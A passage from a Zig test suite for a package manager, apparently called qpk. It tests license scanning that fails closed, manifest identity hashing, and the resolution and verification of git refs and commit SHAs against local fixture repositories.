        try std.testing.expectEqual(prof.endpoints.len, probe.endpoints.items.len);
        for (prof.endpoints, probe.endpoints.items) |want_ep, got_ep| {
            try std.testing.expectEqualStrings(want_ep, got_ep);
        }
        try std.testing.expectEqual(prof.features.len, probe.features.items.len);
        for (prof.features, probe.features.items) |want_f, got_f| {
            try std.testing.expectEqualStrings(want_f, got_f);
        }
        try std.testing.expectEqual(prof.tags.len, probe.tags.items.len);
        for (prof.tags, probe.tags.items) |want_t, got_t| {
            try std.testing.expectEqualStrings(want_t, got_t);
        }
    }
}

test "#437 + #273: license SPDX scan fails closed when directory nesting exceeds depth 64" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);

    // Build a 65-level nested directory tree under a MIT-licensed package with a GPL header at depth 65.
    try tmp.dir.createDirPath(io, "deep_pkg");
    try tmp.dir.writeFile(io, .{
        .sub_path = "deep_pkg/LICENSE",
        .data = "MIT License\nPermission is hereby granted, free of charge, without restriction.\n",
    });
    var sub_buf: std.ArrayListUnmanaged(u8) = .empty;
    defer sub_buf.deinit(alloc);
    try sub_buf.appendSlice(alloc, "deep_pkg");
    for (0..65) |_| {
        try sub_buf.appendSlice(alloc, "/d");
    }
    try tmp.dir.createDirPath(io, sub_buf.items);
    const gpl_rel = try std.fmt.allocPrint(alloc, "{s}/hidden.c", .{sub_buf.items});
    defer alloc.free(gpl_rel);
    try tmp.dir.writeFile(io, .{
        .sub_path = gpl_rel,
        .data = "// " ++ license.MARKER_ASCII ++ " GPL-3.0-only\nint f(void) { return 0; }\n",
    });

    const deep_dir_path = try std.fmt.allocPrint(alloc, "{s}/deep_pkg", .{root});
    defer alloc.free(deep_dir_path);
    var deep_dir = try store_mod.Dir.openPath(alloc, deep_dir_path);
    defer deep_dir.close();

    // Default policy MUST block fail-closed instead of silently skipping depth > 64.
    var rep = try license.checkPackageLicense(alloc, io, &deep_dir, true, null);
    defer rep.deinit();
    try std.testing.expect(rep.blocked);
    try std.testing.expect(rep.block_reason != null);
    try std.testing.expect(std.mem.indexOf(u8, rep.block_reason.?, "64") != null);

    // Control: depth 64 (within limit) with clean MIT source passes.
    try tmp.dir.createDirPath(io, "ok_pkg");
    try tmp.dir.writeFile(io, .{
        .sub_path = "ok_pkg/LICENSE",
        .data = "MIT License\nPermission is hereby granted, free of charge, without restriction.\n",
    });
    sub_buf.clearRetainingCapacity();
    try sub_buf.appendSlice(alloc, "ok_pkg");
    for (0..64) |_| {
        try sub_buf.appendSlice(alloc, "/d");
    }
    try tmp.dir.createDirPath(io, sub_buf.items);
    const ok_rel = try std.fmt.allocPrint(alloc, "{s}/ok.c", .{sub_buf.items});
    defer alloc.free(ok_rel);
    try tmp.dir.writeFile(io, .{
        .sub_path = ok_rel,
        .data = "// " ++ license.MARKER_ASCII ++ " MIT\nint ok(void) { return 1; }\n",
    });
    const ok_dir_path = try std.fmt.allocPrint(alloc, "{s}/ok_pkg", .{root});
    defer alloc.free(ok_dir_path);
    var ok_dir = try store_mod.Dir.openPath(alloc, ok_dir_path);
    defer ok_dir.close();
    var ok_rep = try license.checkPackageLicense(alloc, io, &ok_dir, true, null);
    defer ok_rep.deinit();
    try std.testing.expect(!ok_rep.blocked);

    // Unreadable (mode 000) source file must also fail closed rather than silently skipping SPDX scan.
    if (std.c.geteuid() != 0) {
        try tmp.dir.createDirPath(io, "unreadable_pkg");
        try tmp.dir.writeFile(io, .{
            .sub_path = "unreadable_pkg/LICENSE",
            .data = "MIT License\nPermission is hereby granted, free of charge, without restriction.\n",
        });
        try tmp.dir.writeFile(io, .{
            .sub_path = "unreadable_pkg/secret.c",
            .data = "// " ++ license.MARKER_ASCII ++ " GPL-3.0-only\nint s(void) { return 0; }\n",
        });
        const secret_z = try std.fmt.allocPrintSentinel(alloc, "{s}/unreadable_pkg/secret.c", .{root}, 0);
        defer alloc.free(secret_z);
        try std.testing.expectEqual(@as(c_int, 0), std.c.chmod(secret_z.ptr, 0));
        defer _ = std.c.chmod(secret_z.ptr, 0o644);

        const ur_dir_path = try std.fmt.allocPrint(alloc, "{s}/unreadable_pkg", .{root});
        defer alloc.free(ur_dir_path);
        var ur_dir = try store_mod.Dir.openPath(alloc, ur_dir_path);
        defer ur_dir.close();
        var ur_rep = try license.checkPackageLicense(alloc, io, &ur_dir, true, null);
        defer ur_rep.deinit();
        try std.testing.expect(ur_rep.blocked);
        try std.testing.expect(ur_rep.block_reason != null);
        try std.testing.expect(std.mem.indexOf(u8, ur_rep.block_reason.?, "is not readable") != null);
    }
}

test "#496 (M11): recipe.detectHostProbeWithIoAlloc reads QPK_DEVICE from typed target env" {
    const alloc = std.testing.allocator;

    // F7 (#826): QPK_DEVICE=<id> resolves against quickdevice's hardware catalog; unknown IDs are refused.
    var probe = try recipe.detectHostProbeWithIoAlloc(alloc, std.testing.io, null, null, .{ .device = "nvidia-rtx-3090" });
    defer probe.deinit(alloc);
    try std.testing.expectEqualStrings("nvidia-rtx-3090", probe.device.?);
    try std.testing.expectEqualStrings("nvidia-rtx-3090", probe.device_id.?);
    try std.testing.expectEqualStrings("sm86", probe.gpu_family.?);
    try std.testing.expectError(
        error.UnknownDeviceId,
        recipe.detectHostProbeWithIoAlloc(alloc, std.testing.io, null, null, .{ .device = "unknown-gpu-id" }),
    );
}

test "qpk-base-inputs-v1: invariance, sensitivity, default omission, and tag round-trip" {
    const alloc = std.testing.allocator;

    // 1. Invariant to version, rev, endpoints, and list/map order.
    var m_a = try manifest.Manifest.parseFromYaml(alloc,
        \\package:
        \\  name: app
        \\  version: 0.1.0
        \\libs:
        \\  pkg:
        \\    source: github
        \\    repo: org/pkg
        \\    subdir: packages/core
        \\    version: "^1.0.0"
        \\    endpoints: [metal, cuda]
        \\    files: [src/b.zig, src/a.zig]
        \\    entrypoints:
        \\      metal:
        \\        library: lib/m.dylib
        \\        symbol: init_m
        \\      cuda:
        \\        library: lib/c.so
        \\        symbol: init_c
        \\    adapter:
        \\      kind: cmake
        \\      env:
        \\        Z_FLAG: "2"
        \\        A_FLAG: "1"
        \\      extra_deps:
        \\        z_dep:
        \\          source: github
        \\          repo: org/z
        \\          version: "^1.0.0"
        \\        a_dep:
        \\          source: github
        \\          repo: org/a
        \\          version: "^1.0.0"
        \\
    );
    defer m_a.deinit();

    var m_b = try manifest.Manifest.parseFromYaml(alloc,
        \\package:
        \\  name: app
        \\  version: 0.1.0
        \\libs:
        \\  pkg:
        \\    source: github
        \\    repo: org/pkg
        \\    subdir: packages/core
        \\    rev: 0123456789abcdef0123456789abcdef01234567
        \\    endpoints: [cpu]
        \\    files: [src/a.zig, src/b.zig]
        \\    entrypoints:
        \\      cuda:
        \\        library: lib/c.so
        \\        symbol: init_c
        \\      metal:
        \\        library: lib/m.dylib
        \\        symbol: init_m
        \\    adapter:
        \\      kind: cmake
        \\      env:
        \\        A_FLAG: "1"
        \\        Z_FLAG: "2"
        \\      extra_deps:
        \\        a_dep:
        \\          source: github
        \\          repo: org/a
        \\          version: "^1.0.0"
        \\        z_dep:
        \\          source: github
        \\          repo: org/z
        \\          version: "^1.0.0"
        \\
    );
    defer m_b.deinit();

    const h_a = try fetcher.baseIdentitySha256(alloc, m_a.findDepConst("pkg").?);
    defer alloc.free(h_a);
    const h_b = try fetcher.baseIdentitySha256(alloc, m_b.findDepConst("pkg").?);
    defer alloc.free(h_b);
    try std.testing.expectEqualStrings(h_a, h_b);
    try std.testing.expect(std.mem.startsWith(u8, h_a, manifest.BASE_INPUTS_PREFIX));

    // Tag round-trip and unknown/malformed tag handling.
    const parsed = try manifest.parseBaseIdentity(h_a);
    try std.testing.expectEqualStrings(manifest.BASE_INPUTS_TAG, parsed.tag);
    try std.testing.expectEqual(@as(usize, 64), parsed.hex.len);
    const raw_digest = try manifest.baseIdentityDigest(alloc, m_a.findDepConst("pkg").?);
    const formatted = try manifest.formatBaseIdentity(alloc, &raw_digest);
    defer alloc.free(formatted);
    try std.testing.expectEqualStrings(h_a, formatted);

    try std.testing.expectError(
        error.LegacyLockfile,
        manifest.parseBaseIdentity("qpk-base-inputs-v2:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef"),
    );
    // Tag must be checked before hex shape so future non-hex encodings still report LegacyLockfile.
    try std.testing.expectError(
        error.LegacyLockfile,
        manifest.parseBaseIdentity("qpk-base-inputs-v2:future-nonhex-digest"),
    );
    try std.testing.expectError(
        error.LegacyLockfile,
        manifest.parseBaseIdentity("qpk-base-inputs-v2:"),
    );
    try std.testing.expectError(
        error.InvalidLockfile,
        manifest.parseBaseIdentity("qpk-base-inputs-v1:"),
    );
    // Uppercase hex must be refused (formatBaseIdentity emits lowercase only).
    try std.testing.expectError(
        error.InvalidLockfile,
        manifest.parseBaseIdentity("qpk-base-inputs-v1:0123456789ABCDEF0123456789ABCDEF0123456789ABCDEF0123456789ABCDEF"),
    );
    try std.testing.expectError(error.InvalidLockfile, manifest.parseBaseIdentity("0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef"));
    try std.testing.expectError(error.InvalidLockfile, manifest.parseBaseIdentity("qpk-base-inputs-v1:not-hex"));
    try std.testing.expectError(error.InvalidLockfile, manifest.parseBaseIdentity(":0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef"));

    // 2. Empty/default non-install-affecting fields hash identically to unset,
    //    whereas explicit empty `adapter: {}` disables Tier 1 native detection
    //    and MUST produce a distinct digest from no adapter.
    var d_plain: manifest.DepSpec = .{
        .name = try alloc.dupe(u8, "x"),
        .kind = .lib,
        .source = .git,
        .url = try alloc.dupe(u8, "https://example.invalid/org/x.git"),
    };
    defer d_plain.deinit(alloc);

    var d_defaults: manifest.DepSpec = .{
        .name = try alloc.dupe(u8, "x"),
        .kind = .lib,
        .source = .git,
        .url = try alloc.dupe(u8, "https://example.invalid/org/x.git/"),
        .version = try alloc.dupe(u8, "^1.0.0"),
        .rev = try alloc.dupe(u8, "main"),
        .ref_from_default = true,
        .archive_limits = .{},
    };
    defer d_defaults.deinit(alloc);

    var d_empty_adapter: manifest.DepSpec = .{
        .name = try alloc.dupe(u8, "x"),
        .kind = .lib,
        .source = .git,
        .url = try alloc.dupe(u8, "https://example.invalid/org/x.git"),
        .adapter_overlay = .{},
    };
    defer d_empty_adapter.deinit(alloc);

    const h_plain = try manifest.baseIdentitySha256(alloc, &d_plain);
    defer alloc.free(h_plain);
    const h_defaults = try manifest.baseIdentitySha256(alloc, &d_defaults);
    defer alloc.free(h_defaults);
    const h_empty_adapter = try manifest.baseIdentitySha256(alloc, &d_empty_adapter);
    defer alloc.free(h_empty_adapter);
    try std.testing.expectEqualStrings(h_plain, h_defaults);
    try std.testing.expect(!std.mem.eql(u8, h_plain, h_empty_adapter));

    // 3. Sensitive to every install-affecting input: source, url, subdir, sha256, patches, adapter, kind, build.
    const variants = [_][]const u8{
        "libs:\n  x:\n    source: github\n    repo: org/x\n",
        "kernels:\n  x:\n    source: github\n    repo: org/x\n",
        "libs:\n  x:\n    source: git\n    url: https://github.com/org/x.git\n",
        "libs:\n  x:\n    source: git\n    url: https://github.com/org/other.git\n",
        "libs:\n  x:\n    source: github\n    repo: org/x\n    subdir: sub/a\n",
        "libs:\n  x:\n    source: github\n    repo: org/x\n    sha256: 0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef\n",
        "libs:\n  x:\n    source: github\n    repo: org/x\n    build: zig build\n",
        "libs:\n  x:\n    source: github\n    repo: org/x\n    patches:\n      - patches/a.patch\n",
        "libs:\n  x:\n    source: github\n    repo: org/x\n    adapter: adapters/x.yaml\n",
    };
    var seen: std.StringHashMapUnmanaged(void) = .empty;
    defer {
        var it = seen.keyIterator();
        while (it.next()) |k| alloc.free(k.*);
        seen.deinit(alloc);
    }
    for (variants) |yaml| {
        var mv = try manifest.Manifest.parseFromYaml(alloc, yaml);
        defer mv.deinit();
        const hv = try manifest.baseIdentitySha256(alloc, mv.findDepConst("x").?);
        const gop = try seen.getOrPut(alloc, hv);
        if (gop.found_existing) {
            alloc.free(hv);
            return error.TestExpectedEqual;
        }
    }
    try std.testing.expectEqual(variants.len, seen.count());
}

test "listing cache and selectSharedTag ignore HEAD and refs/heads/* lines" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;

    // 1. selectSharedTag ignores HEAD and refs/heads/* (even a branch named v9.9.9)
    //    and returns the peeled commit SHA for annotated tags.
    const full_listing =
        "9999999999999999999999999999999999999999\tHEAD\n" ++
        "8888888888888888888888888888888888888888\trefs/heads/main\n" ++
        "7777777777777777777777777777777777777777\trefs/heads/v9.9.9\n" ++
        "1111111111111111111111111111111111111111\trefs/tags/v1.0.0\n" ++
        "2222222222222222222222222222222222222222\trefs/tags/v1.3.0\n" ++
        "3333333333333333333333333333333333333333\trefs/tags/v1.3.0^{}\n";

    var match = (try semver.selectSharedTag(alloc, full_listing, &.{"^1.0.0"}, &.{"pkg"}, &.{})).?;
    defer match.deinit(alloc);
    try std.testing.expectEqualStrings("v1.3.0", match.tag);
    try std.testing.expectEqualStrings("1.3.0", match.version);
    try std.testing.expectEqualStrings("3333333333333333333333333333333333333333", match.commit_sha);

    // A range that would only match the v9.9.9 branch must NOT match.
    const no_branch_match = try semver.selectSharedTag(alloc, full_listing, &.{"^9.0.0"}, &.{"pkg"}, &.{});
    try std.testing.expect(no_branch_match == null);

    // 2. GitListingCache normalizes trailing slash and caches per-URL listing in memory.
    try std.testing.expectEqualStrings(
        "https://example.invalid/org/repo.git",
        fetcher.GitListingCache.normalizeUrlKey("https://example.invalid/org/repo.git/"),
    );

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    try tmp.dir.createDirPath(io, "repo");
    try tmp.dir.writeFile(io, .{ .sub_path = "repo/file.txt", .data = "ok\n" });
    const repo_dir = try tmp.dir.realPathFileAlloc(io, "repo", alloc);
    defer alloc.free(repo_dir);

    const tools_mod = @import("tools.zig");
    try tools_mod.runVoid(alloc, io, .git_untrusted_meta, .{ .git_args = &.{ "init", "-q", repo_dir }, .ceiling_dir = "." });
    try tools_mod.runVoid(alloc, io, .git_untrusted_meta, .{ .git_dir = repo_dir, .git_args = &.{ "add", "." }, .ceiling_dir = "." });
    try tools_mod.runVoid(alloc, io, .git_untrusted_meta, .{
        .git_dir = repo_dir,
        .git_args = &.{ "-c", "user.email=test@example.invalid", "-c", "user.name=fixture", "commit", "-qm", "init" },
        .ceiling_dir = ".",
    });
    try tools_mod.runVoid(alloc, io, .git_untrusted_meta, .{
        .git_dir = repo_dir,
        .git_args = &.{ "-c", "user.email=test@example.invalid", "-c", "user.name=fixture", "tag", "-a", "v1.2.0", "-m", "rel" },
        .ceiling_dir = ".",
    });

    var cache: fetcher.GitListingCache = .{};
    defer cache.deinit(alloc);

    const out1 = try cache.getOrFetch(alloc, io, repo_dir, .{});
    try std.testing.expectEqual(@as(usize, 1), cache.count());
    try std.testing.expect(std.mem.indexOf(u8, out1, "\tHEAD\n") != null);
    try std.testing.expect(std.mem.indexOf(u8, out1, "\trefs/tags/v1.2.0^{}\n") != null);

    const repo_slash = try std.fmt.allocPrint(alloc, "{s}/", .{repo_dir});
    defer alloc.free(repo_slash);
    const out2 = try cache.getOrFetch(alloc, io, repo_slash, .{});
    try std.testing.expectEqual(@as(usize, 1), cache.count());
    try std.testing.expectEqualStrings(out1, out2);
}

test "qpk-tag-verify: Expected requires 40- or 64-hex commit SHA and lowercases" {
    const sha1_upper = "AABBCCDDEEFF00112233445566778899AABBCCDD";
    const sha1_lower = "aabbccddeeff00112233445566778899aabbccdd";
    const e1 = try fetcher.Expected.parse(sha1_upper);
    try std.testing.expectEqualStrings(sha1_lower, e1.slice());
    try std.testing.expect(e1.matches(sha1_lower));
    try std.testing.expect(e1.matches(sha1_upper));
    try std.testing.expect(!e1.matches("0000000000000000000000000000000000000000"));
    try std.testing.expect(!e1.matches("aabbccdd"));

    const sha256_upper = "0123456789ABCDEF0123456789ABCDEF0123456789ABCDEF0123456789ABCDEF";
    const sha256_lower = "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef";
    const e2 = try fetcher.Expected.parse(sha256_upper);
    try std.testing.expectEqualStrings(sha256_lower, e2.slice());
    try std.testing.expect(e2.matches(sha256_lower));
    try std.testing.expect(!e2.matches(sha1_lower));

    for ([_][]const u8{
        "",
        "abc1234",
        "111111111111111111111111111111111111111",
        "11111111111111111111111111111111111111111",
        "zzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzz",
        "main",
    }) |bad| {
        try std.testing.expectError(fetcher.FetchError.VersionResolutionFailed, fetcher.Expected.parse(bad));
    }
}

test "qpk-tag-verify: resolveGitRefFromListing follows git rule order and enforces D1 refusals" {
    const alloc = std.testing.allocator;
    const head_sha = "1111111111111111111111111111111111111111";
    const branch_main_sha = "2222222222222222222222222222222222222222";
    const tag_main_obj = "3333333333333333333333333333333333333333";
    const tag_main_peeled = "4444444444444444444444444444444444444444";
    const tag_v1_obj = "5555555555555555555555555555555555555555";
    const tag_v1_peeled = "6666666666666666666666666666666666666666";
    const branch_only_sha = "7777777777777777777777777777777777777777";
    const pull_sha = "8888888888888888888888888888888888888888";

    const listing =
        head_sha ++ "\tHEAD\n" ++
        branch_main_sha ++ "\trefs/heads/main\n" ++
        branch_only_sha ++ "\trefs/heads/feature\n" ++
        tag_main_obj ++ "\trefs/tags/main\n" ++
        tag_main_peeled ++ "\trefs/tags/main^{}\n" ++
        tag_v1_peeled ++ "\trefs/tags/v1.0.0^{}\n" ++
        tag_v1_obj ++ "\trefs/tags/v1.0.0\n" ++
        pull_sha ++ "\trefs/pull/1/head\n";

    // 1. Exact `<name>` matches HEAD, refs/heads/main, and refs/tags/v1.0.0 (taking peeled commit regardless of line order).
    {
        var r = try fetcher.resolveGitRefFromListing(alloc, listing, "HEAD", "pkg", "https://example.invalid/r.git");
        defer r.deinit(alloc);
        try std.testing.expectEqualStrings("HEAD", r.ref);
        try std.testing.expectEqualStrings(head_sha, r.expected.slice());
    }
    {
        var r = try fetcher.resolveGitRefFromListing(alloc, listing, "refs/heads/main", "pkg", "https://example.invalid/r.git");
        defer r.deinit(alloc);
        try std.testing.expectEqualStrings("refs/heads/main", r.ref);
        try std.testing.expectEqualStrings(branch_main_sha, r.expected.slice());
    }
    {
        var r = try fetcher.resolveGitRefFromListing(alloc, listing, "refs/tags/v1.0.0", "pkg", "https://example.invalid/r.git");
        defer r.deinit(alloc);
        try std.testing.expectEqualStrings("refs/tags/v1.0.0", r.ref);
        try std.testing.expectEqualStrings(tag_v1_peeled, r.expected.slice());
    }

    // 2. `refs/<name>` matches `tags/v1.0.0` and `heads/main`.
    {
        var r = try fetcher.resolveGitRefFromListing(alloc, listing, "tags/v1.0.0", "pkg", "https://example.invalid/r.git");
        defer r.deinit(alloc);
        try std.testing.expectEqualStrings("refs/tags/v1.0.0", r.ref);
        try std.testing.expectEqualStrings(tag_v1_peeled, r.expected.slice());
    }
    {
        var r = try fetcher.resolveGitRefFromListing(alloc, listing, "heads/main", "pkg", "https://example.invalid/r.git");
        defer r.deinit(alloc);
        try std.testing.expectEqualStrings("refs/heads/main", r.ref);
        try std.testing.expectEqualStrings(branch_main_sha, r.expected.slice());
    }

    // 3. `refs/tags/<name>` takes precedence over `refs/heads/<name>` (kills heads-before-tags mutant).
    {
        var r = try fetcher.resolveGitRefFromListing(alloc, listing, "main", "pkg", "https://example.invalid/r.git");
        defer r.deinit(alloc);
        try std.testing.expectEqualStrings("refs/tags/main", r.ref);
        try std.testing.expectEqualStrings(tag_main_peeled, r.expected.slice());
    }

    // 4. `refs/heads/<name>` matches branch-only name.
    {
        var r = try fetcher.resolveGitRefFromListing(alloc, listing, "feature", "pkg", "https://example.invalid/r.git");
        defer r.deinit(alloc);
        try std.testing.expectEqualStrings("refs/heads/feature", r.ref);
        try std.testing.expectEqualStrings(branch_only_sha, r.expected.slice());
    }

    // 5. D1 refusals: short SHA (`ShortCommitSha`), refs outside refs/heads and refs/tags (even if present in listing), and literal ^{}.
    for ([_][]const u8{
        "1111111",
        "222222222222",
    }) |short_sha| {
        try std.testing.expectError(
            fetcher.FetchError.ShortCommitSha,
            fetcher.resolveGitRefFromListing(alloc, listing, short_sha, "pkg", "https://example.invalid/r.git"),
        );
    }
    for ([_][]const u8{
        "refs/pull/1/head",
        "pull/1/head",
        "refs/tags/v1.0.0^{}",
        "nonexistent-branch",
    }) |bad_ref| {
        try std.testing.expectError(
            fetcher.FetchError.VersionResolutionFailed,
            fetcher.resolveGitRefFromListing(alloc, listing, bad_ref, "pkg", "https://example.invalid/r.git"),
        );
    }
}

test "qpk-tag-verify: HEAD is exact-only and never falls back to refs/tags/HEAD or refs/heads/HEAD" {
    const alloc = std.testing.allocator;
    const head_sha = "1111111111111111111111111111111111111111";
    const tag_head_obj = "2222222222222222222222222222222222222222";
    const tag_head_peeled = "3333333333333333333333333333333333333333";
    const branch_head_sha = "4444444444444444444444444444444444444444";

    // Listing with refs/tags/HEAD and refs/heads/HEAD but NO HEAD line (unborn/missing remote HEAD).
    const unborn_both =
        branch_head_sha ++ "\trefs/heads/HEAD\n" ++
        tag_head_obj ++ "\trefs/tags/HEAD\n" ++
        tag_head_peeled ++ "\trefs/tags/HEAD^{}\n";

    // Listing with ONLY refs/tags/HEAD (no HEAD line).
    const unborn_tag_only =
        tag_head_peeled ++ "\trefs/tags/HEAD\n";

    // Listing with ONLY refs/heads/HEAD (no HEAD line).
    const unborn_branch_only =
        branch_head_sha ++ "\trefs/heads/HEAD\n";

    // 1. Missing HEAD line MUST be refused even when refs/tags/HEAD and/or refs/heads/HEAD exist.
    for ([_][]const u8{ unborn_both, unborn_tag_only, unborn_branch_only }) |listing| {
        try std.testing.expectError(
            fetcher.FetchError.VersionResolutionFailed,
            fetcher.resolveGitRefFromListing(alloc, listing, "HEAD", "pkg", "https://example.invalid/r.git"),
        );
    }

    // 2. Explicit refs naming HEAD as a tag or branch still resolve normally.
    {
        var r = try fetcher.resolveGitRefFromListing(alloc, unborn_both, "refs/tags/HEAD", "pkg", "https://example.invalid/r.git");
        defer r.deinit(alloc);
        try std.testing.expectEqualStrings("refs/tags/HEAD", r.ref);
        try std.testing.expectEqualStrings(tag_head_peeled, r.expected.slice());
    }
    {
        var r = try fetcher.resolveGitRefFromListing(alloc, unborn_both, "tags/HEAD", "pkg", "https://example.invalid/r.git");
        defer r.deinit(alloc);
        try std.testing.expectEqualStrings("refs/tags/HEAD", r.ref);
        try std.testing.expectEqualStrings(tag_head_peeled, r.expected.slice());
    }
    {
        var r = try fetcher.resolveGitRefFromListing(alloc, unborn_both, "refs/heads/HEAD", "pkg", "https://example.invalid/r.git");
        defer r.deinit(alloc);
        try std.testing.expectEqualStrings("refs/heads/HEAD", r.ref);
        try std.testing.expectEqualStrings(branch_head_sha, r.expected.slice());
    }
    {
        var r = try fetcher.resolveGitRefFromListing(alloc, unborn_both, "heads/HEAD", "pkg", "https://example.invalid/r.git");
        defer r.deinit(alloc);
        try std.testing.expectEqualStrings("refs/heads/HEAD", r.ref);
        try std.testing.expectEqualStrings(branch_head_sha, r.expected.slice());
    }

    // 3. When a real HEAD line is present alongside refs/tags/HEAD and refs/heads/HEAD, HEAD resolves to HEAD.
    const with_head =
        head_sha ++ "\tHEAD\n" ++
        branch_head_sha ++ "\trefs/heads/HEAD\n" ++
        tag_head_peeled ++ "\trefs/tags/HEAD\n";
    {
        var r = try fetcher.resolveGitRefFromListing(alloc, with_head, "HEAD", "pkg", "https://example.invalid/r.git");
        defer r.deinit(alloc);
        try std.testing.expectEqualStrings("HEAD", r.ref);
        try std.testing.expectEqualStrings(head_sha, r.expected.slice());
    }

    // 4. Case/prefix lookalikes ("head", "HEADS") are ordinary shorthand refs, not exact "HEAD".
    const lower_head_sha = "5555555555555555555555555555555555555555";
    const heads_branch_sha = "6666666666666666666666666666666666666666";
    const with_lookalikes =
        head_sha ++ "\tHEAD\n" ++
        lower_head_sha ++ "\trefs/heads/head\n" ++
        heads_branch_sha ++ "\trefs/heads/HEADS\n";
    {
        var r = try fetcher.resolveGitRefFromListing(alloc, with_lookalikes, "head", "pkg", "https://example.invalid/r.git");
        defer r.deinit(alloc);
        try std.testing.expectEqualStrings("refs/heads/head", r.ref);
        try std.testing.expectEqualStrings(lower_head_sha, r.expected.slice());
    }
    {
        var r = try fetcher.resolveGitRefFromListing(alloc, with_lookalikes, "HEADS", "pkg", "https://example.invalid/r.git");
        defer r.deinit(alloc);
        try std.testing.expectEqualStrings("refs/heads/HEADS", r.ref);
        try std.testing.expectEqualStrings(heads_branch_sha, r.expected.slice());
    }
}

fn hostPathForTest() ![]const u8 {
    const qsenv = @import("qsenv");
    var diag: qsenv.ParseDiagnostic = .{};
    const cfg = try qsenv.Config.initForImageFromEnv(.qpk, &diag);
    return cfg.get(.path);
}

test "qpk-tag-verify: full-SHA rev naming annotated tag object is refused with RevNotCommit" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root_dir = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root_dir);
    const repo_dir = try std.fmt.allocPrint(alloc, "{s}/repo", .{root_dir});
    defer alloc.free(repo_dir);
    const store_dir = try std.fmt.allocPrint(alloc, "{s}/store", .{root_dir});
    defer alloc.free(store_dir);

    try tmp.dir.createDirPath(io, "repo");
    try tmp.dir.writeFile(io, .{
        .sub_path = "repo/LICENSE",
        .data = "MIT License\nPermission is hereby granted, free of charge, without restriction.\n",
    });
    try tmp.dir.writeFile(io, .{ .sub_path = "repo/data.txt", .data = "ok\n" });

    const tools_mod = @import("tools.zig");
    try tools_mod.runVoid(alloc, io, .git_untrusted_meta, .{ .git_args = &.{ "init", "-q", repo_dir }, .ceiling_dir = "." });
    try tools_mod.runVoid(alloc, io, .git_untrusted_meta, .{ .git_dir = repo_dir, .git_args = &.{ "add", "." }, .ceiling_dir = "." });
    try tools_mod.runVoid(alloc, io, .git_untrusted_meta, .{
        .git_dir = repo_dir,
        .git_args = &.{ "-c", "user.email=test@example.invalid", "-c", "user.name=fixture", "commit", "-qm", "init" },
        .ceiling_dir = ".",
    });
    try tools_mod.runVoid(alloc, io, .git_untrusted_meta, .{
        .git_dir = repo_dir,
        .git_args = &.{ "-c", "user.email=test@example.invalid", "-c", "user.name=fixture", "tag", "-a", "v1.0.0", "-m", "annotated" },
        .ceiling_dir = ".",
    });

    var tag_res = try tools_mod.run(alloc, io, .git_untrusted_meta, .{
        .git_dir = repo_dir,
        .git_args = &.{ "rev-parse", "refs/tags/v1.0.0" },
        .ceiling_dir = ".",
    });
    defer tag_res.deinit(alloc);
    const tag_oid = std.mem.trim(u8, tag_res.stdout, " \t\r\n");

    var commit_res = try tools_mod.run(alloc, io, .git_untrusted_meta, .{
        .git_dir = repo_dir,
        .git_args = &.{ "rev-parse", "refs/tags/v1.0.0^{commit}" },
        .ceiling_dir = ".",
    });
    defer commit_res.deinit(alloc);
    const commit_oid = std.mem.trim(u8, commit_res.stdout, " \t\r\n");
    try std.testing.expect(!std.mem.eql(u8, tag_oid, commit_oid));

    const real_repo = try std.Io.Dir.cwd().realPathFileAlloc(io, repo_dir, alloc);
    defer alloc.free(real_repo);
    const instead_key = try std.fmt.allocPrint(alloc, "url.file://{s}.insteadOf", .{real_repo});
    defer alloc.free(instead_key);

    var env_map: std.StringHashMapUnmanaged([]const u8) = .empty;
    defer env_map.deinit(alloc);
    try env_map.put(alloc, "PATH", try hostPathForTest());
    try env_map.put(alloc, "GIT_CONFIG_COUNT", "1");
    try env_map.put(alloc, "GIT_CONFIG_KEY_0", instead_key);
    try env_map.put(alloc, "GIT_CONFIG_VALUE_0", "https://github.com/fixture/ann.git");

    // 1. Full-SHA rev naming annotated tag object -> refused with RevNotCommit.
    {
        var dep: manifest.DepSpec = .{
            .name = try alloc.dupe(u8, "ann"),
            .kind = .lib,
            .source = .github,
            .repo = try alloc.dupe(u8, "fixture/ann"),
            .rev = try alloc.dupe(u8, tag_oid),
        };
        defer dep.deinit(alloc);
        try std.testing.expectError(
            fetcher.FetchError.RevNotCommit,
            fetcher.installDepWithOptions(alloc, io, &dep, "metal", .{
                .target_triple = manifest.TargetTriple{ .backend = "metal", .os = "macos", .arch = "arm64" },
                .allow_resolution = true,
                .store_root = store_dir,
                .tool_env = tools_mod.EnvLookup.fromMap(&env_map),
            }),
        );
    }

    // 2. Full-SHA rev naming the peeled commit object -> succeeds.
    {
        var dep: manifest.DepSpec = .{
            .name = try alloc.dupe(u8, "ann"),
            .kind = .lib,
            .source = .github,
            .repo = try alloc.dupe(u8, "fixture/ann"),
            .rev = try alloc.dupe(u8, commit_oid),
        };
        defer dep.deinit(alloc);
        var entry = try fetcher.installDepWithOptions(alloc, io, &dep, "metal", .{
            .target_triple = manifest.TargetTriple{ .backend = "metal", .os = "macos", .arch = "arm64" },
            .allow_resolution = true,
            .store_root = store_dir,
            .tool_env = tools_mod.EnvLookup.fromMap(&env_map),
        });
        defer entry.deinit(alloc);
        try std.testing.expectEqualStrings(commit_oid, entry.commit.?);
    }
}

test "#1784: files: with subdir: installs a package and its neighbours from one commit" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    const tools_mod = @import("tools.zig");

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const repo_dir = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}/repo", .{&tmp.sub_path});
    defer alloc.free(repo_dir);
    for ([_][]const u8{ "demo", "near", "other" }) |name| {
